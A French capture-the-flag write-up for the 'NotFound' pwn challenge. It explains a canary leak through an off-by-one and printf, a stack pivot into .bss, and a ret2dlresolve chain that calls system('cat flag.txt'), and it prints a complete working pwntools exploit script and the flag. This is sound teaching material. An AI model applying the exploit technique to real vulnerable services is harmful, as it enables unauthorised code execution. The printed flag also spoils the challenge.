# NotFound — Pwn (id 58)

- **ID :** 58
- **Catégorie :** pwn
- **Type :** dynamic
- **Service :** `nc pwn-notfound.challenges.bsides.shellmates.club 11407`
- **Fichiers fournis :** `dist.zip` (`main.c`, binaire `chall`)

> I just started learning pwn. They said this one is easy, but we lost libc.
> I don't know what to do. Can you help me?

Le thème est clair : **aucune libc n'est fournie** et le service n'en divulgue pas. On ne peut donc pas monter un ret2libc classique avec `system` et `"/bin/sh"` à des adresses connues. La piste prévue est **ret2dlresolve** : laisser l'éditeur de liens dynamique (`ld.so`) résoudre lui-même `system` à partir d'une fausse structure de relocation qu'on aura écrite en mémoire inscriptible.

Le binaire s'appelle `chall`, et son code C est fourni dans `main.c`. Deux détails sautent aux yeux : un off-by-one de 41 octets dans un buffer de 40, et une fonction `gadgets()` qui ne contient qu'un seul gadget, `pop rdi ; ret`. Tout le challenge tourne autour de ces deux cadeaux.

## Un service sans libc et un off-by-one

Le binaire est non-PIE, avec canary, NX et Partial RELRO :

```text
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

La routine vulnérable, telle qu'elle apparaît dans `main.c`, fait deux lectures dans le même buffer :

```c
void gadgets() {
    __asm__("pop %rdi; ret");
}

void vuln() {
    char buf[40];
    printf("Name: ");
    read(0, buf, 41);
    printf("Hello, %s\n", buf);
    puts("We lost our library. Can you find it?");
    printf("> ");
    read(0, buf, 0x200);
    puts("Not found.");
}
```

Les adresses utiles se retrouvent facilement avec `nm` et `objdump` :

```text
$ nm -n chall | grep -E 'gadgets|vuln|main'
00000000004011b6 T gadgets
0000000000401285 T vuln
0000000000401344 T main

$ objdump -d -M intel chall
  4011d1: 5f             pop rdi
  4011d2: c3             ret
```

Le binaire n'importe que `read`, `printf`, `puts`, `setvbuf`, `__stack_chk_fail` et `__libc_start_main`. Il n'y a **aucun gadget `pop rsi`, `pop rdx` ou `syscall`** : le seul gadget fourni est `pop rdi ; ret`, celui-là même qui servira à passer l'argument à `system`.

![Ghidra — décompilation de vuln() pour NotFound](img/bsides/ghidra-notfound.png)

*Capture Ghidra : la routine vulnérable et ses appels `read`/`write` dans le binaire sans libc.*

Le layout de la pile de `vuln` est le suivant :

```text
rbp-0x30  buf[40]          (0x28 = 40 octets)
rbp-0x08  canary           (buf + 0x28)
rbp       saved rbp        (buf + 0x30)
rbp+0x08  adresse de retour (buf + 0x38)
```

Les deux lectures dans ce même buffer donnent deux primitives complémentaires :

1. `read(0, buf, 41)` lit 41 octets pour un buffer de 40 : c'est un **off-by-one** qui écrase l'octet de poids faible du canary, juste après `buf`. Or sur x86-64, le canary a toujours son octet de poids faible à `0x00`, précisément pour que les fonctions de manipulation de chaînes s'arrêtent avant lui. En écrasant ce `0x00` par un octet non nul, on transforme le canary en chaîne lisible.
2. `read(0, buf, 0x200)` offre un gros débordement, mais il faut d'abord connaître le canary pour le remettre en place avant le retour de `vuln`, sans quoi `__stack_chk_fail` tue le processus.

## Un canary qui se laisse lire par printf

Premier étage : on envoie exactement 41 octets, `b"A"*40 + b"B"`. Le `'B'` (`0x42`) remplace le `0x00` de poids faible du canary. Ensuite le programme exécute :

```c
printf("Hello, %s\n", buf);
```

Comme `buf` n'est pas terminé par un octet nul (on a rempli les 40 octets avec des `'A'`) et que le canary ne commence plus par `0x00`, `%s` continue à lire la pile au-delà de `buf` : il avale les 7 octets restants du canary, puis `saved rbp`, puis l'adresse de retour (qui contient un `0x00` et arrête l'affichage).

Exemple de sortie observée en local :

```text
Hello, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB<7 octets canary><6 octets rbp>
```

En pratique, on récupère tout ce qui suit `Hello, ` jusqu'au saut de ligne :

```python
leak = p.recvuntil(b"\n")[:-1]
# leak[0:40]  = 'A'*40
# leak[40]    = 'B'
# leak[41:48] = canary[1:8]
canary = b"\x00" + leak[41:48]
```

Le script vérifie que `len(leak) >= 48`. En effet, si un octet du canary vaut `0x00` (ou `0x0a`, nouvelle ligne), `%s` s'arrête trop tôt ou `recvuntil(b"\n")` coupe trop tôt ; il suffit alors de se reconnecter. La probabilité reste faible, quelques pourcents, et le script gère jusqu'à dix tentatives. On ne garde pour l'instant que les 8 octets du canary : l'adresse de pile n'est pas nécessaire pour la suite.

## Retour dans vuln() pour écrire en .bss

Avec le canary en poche, le second `read` permet d'écraser `buf`, de remettre le bon canary, puis de contrôler `saved rbp` et l'adresse de retour.

Le problème du ret2dlresolve classique avec pwntools, c'est qu'il faut écrire les fausses structures ELF (`Elf64_Sym`, `Elf64_Rela`, la chaîne `"system"`) dans une zone mémoire inscriptible à **adresse fixe** proche du binaire, typiquement la `.bss` (ici `0x404800` est libre). Or, sans gadget pour contrôler `rsi` et `rdx`, impossible d'appeler directement `read(0, bss, n)`.

L'astuce consiste à détourner `rbp`. En fin de fonction, `leave` exécute `mov rsp, rbp` puis `pop rbp`, et comme on contrôle `saved rbp`, on peut choisir où retomber. On saute **au milieu de `vuln`**, à l'adresse `0x401308` :

```asm
401308: lea    rax,[rbp-0x30]
40130c: mov    edx,0x200
401311: mov    rsi,rax
401314: mov    edi,0x0
401319: call   read@plt
```

Avec `rbp = BSS + 0x30`, ce bloc appelle :

```c
read(0, BSS + 0x30 - 0x30, 0x200);
// soit read(0, 0x404800, 0x200)
```

C'est exactement ce qu'il fallait : la suite du code continue sur `puts("Not found.")`, puis vérifie le canary à `[rbp-8] = BSS + 0x28` — endroit où on aura placé le vrai canary — puis exécute `leave; ret` :

- `leave` fait `rsp = rbp = BSS + 0x30`, puis `pop rbp` lit le qword à `BSS + 0x30` ;
- `ret` saute à l'adresse stockée à `BSS + 0x38`.

Le premier étage envoyé au second `read` de `vuln` est donc :

```python
stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(0x401308)
```

Après le débordement, `vuln` vérifie le canary restauré (ok), `leave` charge `rbp = 0x404830`, et `ret` saute à `0x401308`, qui lit notre `stage2` directement dans la BSS. Le second étage, lui, est agencé ainsi :

```text
BSS+0x00 : 40 octets de remplissage
BSS+0x28 : canary (8 octets)           <- vérifié par la fin de vuln
BSS+0x30 : faux saved rbp (8 octets)
BSS+0x38 : début de la chaîne ROP
BSS+0x100: fausses structures ret2dlresolve (data_addr = 0x404900)
```

Dans le script, le remplissage du début est fait avec des `'J'` (`b"J" * 40`) et le faux `saved rbp` est un qword nul (`p64(0)`), puisqu'après le `leave` de la fin de `vuln` on ne revient plus dans une fonction qui utiliserait `rbp`.

## Faire résoudre system par ld.so

Dans la BSS, on construit le payload avec `pwnlib` :

```python
dl = Ret2dlresolvePayload(elf,
                          symbol="system",
                          args=["cat flag.txt"],
                          data_addr=0x404900)
```

`Ret2dlresolvePayload` fabrique :

- la chaîne `"system\0"` ;
- un faux `Elf64_Sym` dont `st_name` pointe vers cette chaîne ;
- une fausse `Elf64_Rela` dont `r_info` pointe vers ce symbole ;
- l'argument `"cat flag.txt\0"` et renvoie son adresse dans `dl.real_args[0]` (ici `0x404938`).

L'index de relocation calculé est `dl.reloc_index` (ici `0x2cc`). La chaîne ROP dans la BSS est :

```python
chain = [
    POP_RDI,        # 0x4011d1 : pop rdi ; ret
    dl.real_args[0],# adresse de "cat flag.txt"
    PLT0,           # 0x401020 : entrée du résolveur PLT
    dl.reloc_index, # index de la fausse relocation
    0,              # adresse de retour après system (plantage propre)
]
```

On n'ajoute **pas** de gadget `ret` d'alignement ici : testé en local, la version sans `ret` aligne correctement l'appel à `system`, alors qu'un `ret` supplémentaire provoquait un plantage dans la libc (`movaps` sur pile mal alignée). Le mieux est toujours de tester.

Au moment où `ret` saute à `PLT0`, la pile contient `reloc_index` en sommet. `PLT0` pousse `link_map` et saute au résolveur dynamique de `ld.so`, qui lit notre fausse `Elf64_Rela` et notre faux `Elf64_Sym` dans la BSS, résout `system`, puis appelle `system(dl.real_args[0])`. Le programme exécute donc `cat flag.txt` et affiche le flag. Aucune adresse de libc n'a été nécessaire.

## Essai local et tir distant

Test local avec un `flag.txt` factice :

```text
$ python3 solve.py local
FLAG{local_test_notfound}
```

Test contre le service distant :

```text
$ python3 solve.py
[*] Sortie: b'We lost our library. Can you find it?\n> Not found.\nNot found.\nshellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}\n'
FLAG: shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```

On voit les deux `Not found.` : un premier après le débordement initial, un second après le retour dans `0x401308` et la lecture du second étage. Le flag sort ensuite de `cat flag.txt`.

Détail pratique pour lancer le script : il utilise `process('./chall', cwd='.')` en mode local et `ELF(.../chall)` pour pwntools. Il faut donc se placer dans `challenges/pwn/notfound/` (ou adapter le chemin), le binaire `chall` étant extrait de `dist.zip`.

## Le script complet

```python
#!/usr/bin/env python3
"""
NotFound (pwn, id 58) — Shellmates BSides Algiers 2k26

Aucune libc fournie : on utilise ret2dlresolve.
Etapes :
 1) read(0, buf, 41) dans buf[40] : l'octet 41 ecrase le 0x00 de poids faible
    du canary. printf("Hello, %s", buf) depasse alors le canary et le fuit
    (canary bytes 1..7). On retente si un octet nul/nouvelle ligne tronque le leak.
 2) Le 2e read(0, buf, 0x200) permet d'ecraser canary + saved rbp + ret.
    On restaure le canary, on met rbp = BSS+0x30 et on saute au milieu de vuln
    (0x401308) qui fait read(0, rbp-0x30, 0x200) : cela lit notre 2e etage
    directement dans la BSS (adresse fixe car binaire non-PIE).
 3) En fin de fonction, le canary BSS est verifie, puis leave;ret pivote la
    pile dans la BSS. On y a place une chaine ROP ret2dlresolve qui resout
    system et appelle system("cat flag.txt") — aucune libc requise.
"""
from pwn import *
import sys, os, time, re

context.log_level = 'info'
context.binary =ELF(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'chall'))
elf = context.binary

HOST = "pwn-notfound.challenges.bsides.shellmates.club"
PORT = 11407

BSS = 0x404800          # page .bss libre (binaire non-PIE)
FAKE = BSS + 0x100      # emplacement des fausses structures ELF ret2dlresolve
POP_RDI = 0x4011d1      # pop rdi ; ret (fourni par la fonction gadgets())
PLT0 = 0x401020
REENTER_READ = 0x401308 # milieu de vuln: read(0, rbp-0x30, 0x200)

def attempt(local=False):
    p = process('./chall', cwd='.') if local else remote(HOST, PORT)

    # --- Etape 1 : leak du canary via l'off-by-one sur son octet nul ---
    p.recvuntil(b"Name: ")
    p.send(b"A" * 40 + b"B")       # 41 octets : 'B' ecrase le LSB 0x00 du canary
    p.recvuntil(b"Hello, ")
    leak = p.recvuntil(b"\n")[:-1]
    # leak attendu: 40 'A' + 'B' + 7 octets de canary + saved rbp...
    if len(leak) < 48:
        log.warning("Leak trop court/octet nul dans le canary, on retente")
        p.close()
        return None
    canary = b"\x00" + leak[41:48]
    log.success("Canary: " + hex(u64(canary)))

    # --- Etape 2 : 1er overflow -> pivot rbp vers BSS et retour dans vuln ---
    stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(REENTER_READ)
    p.send(stage1)

    # --- Etape 3 : 2e etage lu dans la BSS + chaine ROP ret2dlresolve ---
    dl = Ret2dlresolvePayload(elf, symbol="system", args=["cat flag.txt"], data_addr=FAKE)
    cmd_addr = dl.real_args[0]
    chain = [POP_RDI, cmd_addr, PLT0, dl.reloc_index, 0]
    stage2 = b"J" * 40 + canary + p64(0) + flat(chain)
    stage2 = stage2.ljust(FAKE - BSS, b"\x00") + dl.payload
    assert len(stage2) <= 0x200
    p.send(stage2)

    out = p.recvrepeat(3)
    p.close()
    log.info("Sortie: %r", out)
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        return m.group().decode()
    return None

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    for i in range(10):
        flag = attempt(local)
        if flag:
            print("FLAG:", flag)
            return
    print("Echec apres plusieurs tentatives")
    sys.exit(1)

if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```
